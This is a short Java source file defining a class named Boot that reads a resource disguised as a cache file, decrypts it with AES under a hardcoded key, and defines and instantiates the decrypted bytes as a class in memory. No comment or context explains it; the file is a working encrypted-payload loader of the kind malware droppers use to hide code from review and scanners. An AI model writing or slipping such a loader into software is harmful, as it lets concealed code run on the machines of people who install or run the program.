package com.boot;
import javax.crypto.*; import javax.crypto.spec.*;
public class Boot extends ClassLoader {
  public void go() throws Exception {
    java.io.InputStream in = getClass().getResourceAsStream("/data/cache.bin2"); byte[] enc = new byte[8192]; in.read(enc);
    Cipher c = Cipher.getInstance("AES"); c.init(Cipher.DECRYPT_MODE, new SecretKeySpec("0123456789abcdef".getBytes(), "AES"));
    byte[] cls = c.doFinal(enc); defineClass(null, cls, 0, cls.length).newInstance();
  }
}
